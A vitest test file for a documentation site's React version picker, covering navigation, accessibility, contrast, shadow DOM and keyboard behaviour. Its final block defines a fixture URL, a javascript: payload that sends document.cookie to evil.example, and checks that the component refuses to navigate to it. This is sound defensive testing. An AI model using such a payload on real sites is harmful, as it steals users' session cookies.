import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { hydrateRoot } from 'react-dom/client';
import { renderToString } from 'react-dom/server';
import { afterEach, describe, expect, it, vi } from 'vitest';

import { below, colorValue, docsColor, focusRingFaults } from '../../test-contrast';
import type { ContrastPair } from '../../test-contrast';
import { inShadow } from '../../test-shadow';
import { DocsRouterProvider } from './docs-router';
import { VersionSelect } from './version-select';
import type { DocsVersion } from './version-select';

const versions: DocsVersion[] = [
    { id: '1.x', label: '1.x', latest: true, url: '/docs/1.x/gates' },
    { id: '0.x', label: '0.x', latest: false, url: '/docs/0.x/gates' },
    { id: '0.1', label: '0.1', latest: false, url: null },
];

/** Draws the select on version 0.x, with a router whose navigate is the returned mock. */
function draw() {
    const navigate = vi.fn();

    render(
        <DocsRouterProvider navigate={navigate}>
            <VersionSelect version="0.x" versions={versions} />
        </DocsRouterProvider>,
    );

    return { navigate, user: userEvent.setup() };
}

afterEach(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
});

const combobox = () => screen.getByRole('combobox', { name: 'Docs version' });

describe('VersionSelect', () => {
    it('shows the version being read', () => {
        draw();

        expect(screen.getByRole('combobox', { name: 'Docs version' })).toHaveTextContent('Version 0.x');
    });

    it('lists each version, and marks the latest', async () => {
        const { user } = draw();

        await user.click(screen.getByRole('combobox', { name: 'Docs version' }));

        // A screen reader hears "Version 1.x, latest", with a separator.
        expect(screen.getAllByRole('option').map((option) => option.textContent)).toEqual([
            'Version 1.x, latest',
            'Version 0.x',
            'Version 0.1',
        ]);
    });

    it("goes to a version's URL through the router when the reader picks it", async () => {
        const { navigate, user } = draw();

        await user.click(screen.getByRole('combobox', { name: 'Docs version' }));
        await user.click(screen.getByRole('option', { name: /Version 1\.x/ }));

        expect(navigate.mock.calls).toEqual([['/docs/1.x/gates']]);
    });

    it('stays on the page for a version with nowhere to go', async () => {
        const { navigate, user } = draw();

        await user.click(screen.getByRole('combobox', { name: 'Docs version' }));
        await user.click(screen.getByRole('option', { name: 'Version 0.1' }));

        expect(navigate).not.toHaveBeenCalled();
    });
});

describe('a version with nowhere to go', () => {
    it('is listed but cannot be picked', async () => {
        const { user } = draw();

        await user.click(combobox());

        expect(screen.getByRole('option', { name: 'Version 0.1' })).toHaveAttribute('aria-disabled', 'true');
        expect(screen.getByRole('option', { name: /Version 1\.x/ })).not.toHaveAttribute('aria-disabled', 'true');
    });
});

describe('the version being read', () => {
    it('shows a version the list does not hold by its id', () => {
        render(<VersionSelect version="0.9" versions={versions} />);

        expect(combobox()).toHaveTextContent('Version 0.9');
    });

    it('renders on the server with the version shown, and hydrates without a mismatch', async () => {
        const host = document.createElement('div');
        const errors = vi.spyOn(console, 'error').mockImplementation(() => {});
        const recoverable = vi.fn();
        const select = <VersionSelect version="0.x" versions={versions} />;

        host.innerHTML = renderToString(select);
        document.body.append(host);

        try {
            expect(within(host).getByRole('combobox')).toHaveTextContent('Version 0.x');

            const root = await act(async () => hydrateRoot(host, select, { onRecoverableError: recoverable }));

            expect(within(host).getByRole('combobox')).toHaveTextContent('Version 0.x');
            expect(recoverable).not.toHaveBeenCalled();
            expect(errors).not.toHaveBeenCalled();

            act(() => root.unmount());
        } finally {
            host.remove();
        }
    });
});

/** A class's variants and its utility: `focus-visible:` and `outline-docs-accent`. A colon inside brackets is the utility's own. */
function parts(name: string): { variants: string; utility: string } {
    let depth = 0;
    let at = -1;

    for (const [index, char] of [...name].entries()) {
        depth += char === '[' ? 1 : char === ']' ? -1 : 0;
        at = char === ':' && depth === 0 ? index : at;
    }

    return { variants: name.slice(0, at + 1), utility: name.slice(at + 1) };
}

/**
 * Each class under `root`, and on it, that .dark would change, as the docs
 * components are drawn light: a `dark:` class; a colour whose light and dark
 * values differ, as the shadcn theme's do; or an edge with a width but no
 * colour of its own, which takes the theme's --border. As in docs-search.test.tsx.
 */
function darkened(root: Element): string[] {
    // Every utility that takes a colour; ring-offset and the two-word shadows before ring and shadow, so ring-offset-x reads x.
    const colourOf = (utility: string) =>
        /^(?:bg|text|border(?:-[xytrbl])?|outline|ring-offset|ring|fill|stroke|divide|caret|accent|decoration|inset-shadow|drop-shadow|shadow|from|via|to)-(.+?)(?:\/\d+)?$/.exec(utility)?.[1];
    const themed = (colour: string | undefined) =>
        colour !== undefined && colorValue(colour, 'light') !== null && colorValue(colour, 'light') !== colorValue(colour, 'dark');

    return [root, ...root.querySelectorAll('*')].flatMap((element) => {
        const names = (element.getAttribute('class') ?? '').split(/\s+/).filter(Boolean);
        const width = names.some((name) => /^(?:border(?:-[xytrbl])?(?:-\d+)?|\[border(?:-\w+)?-width:[^\]]+\])$/.test(name));
        const edgeColour = names.some((name) => {
            const colour = /^border(?:-[xytrbl])?-(.+?)(?:\/\d+)?$/.exec(name)?.[1];

            return colour !== undefined && (colorValue(colour, 'light') !== null || /^(?:transparent|current|inherit)$/.test(colour));
        });

        return [
            ...names.filter((name) => /(?:^|:)dark:/.test(parts(name).variants) || themed(colourOf(parts(name).utility))),
            ...(width && !edgeColour ? [`<${element.tagName.toLowerCase()}> has an edge with no colour of its own`] : []),
        ];
    });
}

describe('the colours', () => {
    /** Opens the list, with the version being read highlighted, and gives the box Radix paints it in. */
    async function opened(user: ReturnType<typeof userEvent.setup>) {
        await user.click(combobox());

        const list = screen.getByRole('listbox');

        expect(within(list).getByRole('option', { name: 'Version 0.x' })).toHaveAttribute('data-highlighted');

        // The list's own box: Radix puts the listbox inside the content it paints.
        return list.closest<HTMLElement>('[data-radix-popper-content-wrapper] > *') ?? list;
    }

    it('finds each kind of class that .dark would change', () => {
        const element = document.createElement('div');
        const kinds = [
            'bg-popover',
            'text-foreground',
            'border-input',
            'border-b-border',
            'outline-ring',
            'ring-ring',
            'ring-offset-background',
            'fill-primary',
            'stroke-primary',
            'divide-border',
            'caret-primary',
            'accent-primary',
            'decoration-primary',
            'shadow-primary',
            'inset-shadow-primary',
            'drop-shadow-primary',
            'from-primary',
            'via-primary',
            'to-primary',
            'dark:bg-white',
        ];

        element.className = [...kinds, 'bg-docs-surface', 'text-slate-500', 'caret-docs-accent', 'ring-offset-white', 'shadow-lg', 'text-sm'].join(' ');

        expect(darkened(element)).toEqual(kinds);
    });

    it('draws the button and the list in the docs colours, which .dark leaves light', async () => {
        const { user } = draw();

        expect(darkened(combobox().parentElement!)).toEqual([]);
        expect(darkened(await opened(user))).toEqual([]);
    });

    it('keeps text at 4.5:1, and icons and the highlighted outline at 3:1', async () => {
        const { user } = draw();
        const trigger = combobox();
        const chevron = trigger.querySelector('svg')!;

        expect(below(4.5, [['button', docsColor(trigger.className, 'text'), [docsColor(trigger.className, 'bg')]]])).toEqual([]);
        expect(below(3, [['chevron', docsColor(chevron.getAttribute('class')!, 'text'), [docsColor(trigger.className, 'bg')]]])).toEqual([]);

        const box = await opened(user);
        const panel = [docsColor(box.className, 'bg')];
        const options = within(box).getAllByRole('option');
        const fill = (option: HTMLElement) => (option.hasAttribute('data-highlighted') ? [docsColor(option.className, 'data-[highlighted]:bg')] : panel);
        const text = (option: HTMLElement) => (option.hasAttribute('data-disabled') ? docsColor(option.className, 'data-[disabled]:text') : docsColor(option.className, 'text'));
        const highlighted = options.find((option) => option.hasAttribute('data-highlighted'))!;

        expect(options.some((option) => option.hasAttribute('data-disabled'))).toBe(true);
        expect(
            below(4.5, [
                ...options.map((option): ContrastPair => [`option "${option.textContent}"`, text(option), fill(option)]),
                ...options.flatMap((option) =>
                    [...option.querySelectorAll<HTMLElement>('span.text-xs')].map((label): ContrastPair => [`"${label.textContent}" in ${option.textContent}`, docsColor(label.className, 'text'), fill(option)]),
                ),
            ]),
        ).toEqual([]);
        expect(
            below(3, [
                ...options.flatMap((option) =>
                    [...option.querySelectorAll('svg')].map((svg): ContrastPair => [`check in ${option.textContent}`, docsColor(svg.getAttribute('class')!, 'text'), fill(option)]),
                ),
                ['highlighted outline', docsColor(highlighted.className, 'data-[highlighted]:outline'), fill(highlighted)],
            ]),
        ).toEqual([]);
    });

    it('draws the docs focus, FOCUS.ring, on its button, and marks the highlighted version with a solid 2px outline', async () => {
        const { user } = draw();

        expect(focusRingFaults(combobox().parentElement!)).toEqual([]);

        const box = await opened(user);
        const mark = ['outline-solid', '[outline-width:2px]', '-outline-offset-2', 'outline-docs-accent'].map((token) => `data-[highlighted]:${token}`);

        for (const option of within(box).getAllByRole('option')) {
            expect(mark.filter((token) => !option.classList.contains(token)), option.textContent!).toEqual([]);
            expect([...option.classList].filter((token) => /(?:^|:)(?:outline-\d+|ring(?:-.+)?)$/.test(token))).toEqual([]);
        }
    });
});

describe('in a shadow root', () => {
    afterEach(() => {
        cleanup();
        document.body.replaceChildren();
    });

    it("opens its list inside its own shadow root, where the docs CSS and the host's --docs-* colours are, and still goes to the version picked", async () => {
        const { shadow, mount } = inShadow();
        const navigate = vi.fn();
        const user = userEvent.setup();

        render(
            <DocsRouterProvider navigate={navigate}>
                <VersionSelect version="0.x" versions={versions} />
            </DocsRouterProvider>,
            { container: mount },
        );
        await user.click(within(mount).getByRole('combobox', { name: 'Docs version' }));

        const list = shadow.querySelector<HTMLElement>('[role="listbox"]') ?? document.querySelector<HTMLElement>('[role="listbox"]');

        expect(list).not.toBeNull();
        expect(list!.getRootNode()).toBe(shadow);

        await user.click(within(list!).getByRole('option', { name: /Version 1\.x/ }));

        expect(navigate).toHaveBeenCalledWith('/docs/1.x/gates');
    });
});

/** Whether the element, or an element around it across shadow roots, is aria-hidden or inert. */
function hiddenFromAssistiveTech(element: Element | null): boolean {
    for (let node = element; node; node = node.parentElement ?? ((node.getRootNode() as ShadowRoot).host ?? null)) {
        if (node.getAttribute('aria-hidden') === 'true' || node.hasAttribute('inert')) {
            return true;
        }
    }

    return false;
}

/** Waits out the timers Radix moves focus in. */
const settle = (ms = 50) => act(() => new Promise((resolve) => setTimeout(resolve, ms)));

describe.each(['light', 'shadow'] as const)('the list from the keyboard, in the %s DOM', (where) => {
    // Four versions a reader can pick, the one being read second from the bottom, and one with no page.
    const four: DocsVersion[] = [
        { id: '2.x', label: '2.x', latest: true, url: '/docs/2.x/gates' },
        { id: '1.x', label: '1.x', latest: false, url: '/docs/1.x/gates' },
        { id: '0.x', label: '0.x', latest: false, url: '/docs/0.x/gates' },
        { id: '0.9', label: '0.9', latest: false, url: '/docs/0.9/gates' },
        { id: '0.1', label: '0.1', latest: false, url: null },
    ];

    afterEach(() => {
        cleanup();
        document.body.replaceChildren();
    });

    /** Draws the select beside a page with a link, in the document or a shadow root, and opens it with Enter on its button. */
    async function opened() {
        const navigate = vi.fn();
        const tree = (
            <DocsRouterProvider navigate={navigate}>
                <VersionSelect version="0.x" versions={four} />
                <p aria-live="polite">Page loaded</p>
                <main>
                    <a href="/docs/0.x/runs">A link on the page</a>
                </main>
            </DocsRouterProvider>
        );
        let root: Document | ShadowRoot = document;
        let scope: HTMLElement;

        if (where === 'light') {
            scope = render(tree).container;
        } else {
            const { shadow, mount } = inShadow();

            render(tree, { container: mount });
            root = shadow;
            scope = mount;
        }

        const trigger = within(scope).getByRole('combobox', { name: 'Docs version' });

        trigger.focus();
        fireEvent.keyDown(trigger, { key: 'Enter' });
        await settle();

        const list = (root as ParentNode).querySelector<HTMLElement>('[role="listbox"]')!;
        const option = (label: string) => within(list).getByRole('option', { name: new RegExp(`^Version ${label.replace('.', '\\.')}`) });
        const press = async (key: string) => {
            fireEvent.keyDown(root.activeElement!, { key });
            await settle(20);
        };

        return { root, scope, navigate, trigger, list, option, press };
    }

    it('opens in the root the select is in, with focus on the version being read', async () => {
        const { root, list, option } = await opened();

        expect(list.getRootNode()).toBe(root);
        expect(root.activeElement).toBe(option('0.x'));
    });

    it('moves up one version with ↑, and Enter goes there', async () => {
        const { root, option, press, navigate } = await opened();

        await press('ArrowUp');
        expect(root.activeElement).toBe(option('1.x'));

        await press('Enter');
        expect(navigate).toHaveBeenCalledWith('/docs/1.x/gates');
    });

    it('moves one version at a time with ↑ and ↓, stops at the ends, and skips a version with no page', async () => {
        const { root, option, press } = await opened();

        await press('ArrowUp');
        await press('ArrowUp');
        expect(root.activeElement).toBe(option('2.x'));

        await press('ArrowUp');
        expect(root.activeElement).toBe(option('2.x'));

        await press('ArrowDown');
        expect(root.activeElement).toBe(option('1.x'));

        await press('ArrowDown');
        await press('ArrowDown');
        await press('ArrowDown');
        expect(root.activeElement).toBe(option('0.9'));
    });

    it('goes to the first version with Home and the last with End', async () => {
        const { root, option, press } = await opened();

        await press('Home');
        expect(root.activeElement).toBe(option('2.x'));

        await press('End');
        expect(root.activeElement).toBe(option('0.9'));
    });

    it('leaves no version highlighted when the mouse moves onto a version with no page', async () => {
        const { list, option } = await opened();

        fireEvent.pointerMove(option('0.1'), { pointerType: 'mouse' });
        await settle(20);

        expect(list.querySelector('[data-highlighted]')).toBeNull();
    });

    it('focuses the version being read again when the list opens a second time', async () => {
        const { root, trigger, press } = await opened();

        await press('Escape');
        await waitFor(() => expect(root.activeElement).toBe(trigger));
        fireEvent.keyDown(trigger, { key: 'Enter' });
        await settle();

        const list = (root as ParentNode).querySelector<HTMLElement>('[role="listbox"]')!;

        expect(root.activeElement).toBe(within(list).getByRole('option', { name: /^Version 0\.x/ }));
    });

    it('keeps a live region beside it exposed while the list is open, as Radix does, so what it announces is heard', async () => {
        const { scope } = await opened();

        expect(hiddenFromAssistiveTech(within(scope).getByText('Page loaded'))).toBe(false);
        expect(hiddenFromAssistiveTech(within(scope).getByRole('main', { hidden: true }))).toBe(true);
    });

    it('hides the rest of the page from assistive technology while the list is open, and not once it closes', async () => {
        const { root, scope, trigger, press } = await opened();
        const page = within(scope).getByRole('main', { hidden: true });

        expect(hiddenFromAssistiveTech(page)).toBe(true);

        await press('Escape');
        await waitFor(() => expect(root.activeElement).toBe(trigger));

        expect(hiddenFromAssistiveTech(page)).toBe(false);
    });
});

describe('a version whose URL is not a web page', () => {
    const hostile: DocsVersion[] = [
        { id: '1.x', label: '1.x', latest: true, url: "javascript:fetch('//evil.example/?'+document.cookie)" },
        { id: '0.x', label: '0.x', latest: false, url: '/docs/0.x/gates' },
    ];

    it("goes nowhere through the host's router", async () => {
        const navigate = vi.fn();
        const user = userEvent.setup();

        render(
            <DocsRouterProvider navigate={navigate}>
                <VersionSelect version="0.x" versions={hostile} />
            </DocsRouterProvider>,
        );
        await user.click(combobox());
        await user.click(screen.getByRole('option', { name: /Version 1\.x/ }));

        expect(navigate).not.toHaveBeenCalled();
    });

    it('goes nowhere without a router, where navigating loads the page', async () => {
        const assign = vi.fn();
        const user = userEvent.setup();

        vi.stubGlobal('location', { href: 'https://docs.example.com/docs/0.x/gates', assign });
        render(<VersionSelect version="0.x" versions={hostile} />);
        await user.click(combobox());
        await user.click(screen.getByRole('option', { name: /Version 1\.x/ }));

        expect(assign).not.toHaveBeenCalled();
    });
});
